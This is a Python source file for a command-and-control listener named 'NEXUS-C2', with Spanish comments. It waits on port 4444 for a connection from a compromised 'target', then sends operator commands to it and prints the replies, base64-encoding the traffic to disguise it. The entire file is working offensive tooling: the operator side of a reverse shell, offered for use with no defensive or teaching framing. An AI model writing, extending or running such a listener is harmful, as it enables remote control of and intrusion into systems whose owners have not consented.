#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
[!] NEXUS-C2 // ENCODED COMMAND & CONTROL LISTENER
[>] AUTHOR: 5fdev
[>] ARCHITECTURE: Asymmetric TCP / Base64 Traffic Obfuscation
"""

import socket
import base64
import sys

# Colores de Consola
G = '\033[92m'
R = '\033[91m'
W = '\033[0m'

def x_encode(data):
    """Ofusca el payload saliente."""
    return base64.b64encode(data.encode('utf-8')).decode('utf-8')

def x_decode(data):
    """Decodifica la telemetría entrante."""
    return base64.b64decode(data).decode('utf-8')

def banner():
    print(f"""{G}
    _  _ _____  ___   _ ___     ___ ___  
   | \| | __\ \/ / | | / __|___/ __|_  ) 
   | .` | _| >  <| |_| \__ \___| (__ / /  
   |_|\_|___/_/\_\\___/|___/    \___/___| 
    
   [!] INITIATING SECURE LISTENER ON 0.0.0.0:4444...
   [>] TRAFFIC OBFUSCATION: ENABLED
{W}""")

def main():
    banner()
    host = '0.0.0.0'
    port = 4444

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((host, port))
        s.listen(1)
        
        conn, addr = s.accept()
        print(f"{G}[+] SECURE UPLINK ESTABLISHED WITH TARGET: {addr[0]}{W}")

        while True:
            cmd = input(f"{R}NEXUS@SESSION > {W}")
            
            if cmd.strip() == "":
                continue
                
            if cmd.lower() == "exit":
                conn.send(x_encode("exit").encode('utf-8'))
                conn.close()
                s.close()
                sys.exit()
            
            # Enviar comando ofuscado
            conn.send(x_encode(cmd).encode('utf-8'))
            
            # Recibir respuesta ofuscada y decodificar
            client_response = conn.recv(8192).decode('utf-8')
            print(x_decode(client_response), end="")
    
    except KeyboardInterrupt:
        print(f"\n{R}[-] LISTENER TERMINATED BY OPERATOR.{W}")
        sys.exit()
    except Exception as e:
        print(f"\n{R}[-] CRITICAL ERROR: {e}{W}")

if __name__ == "__main__":
    main()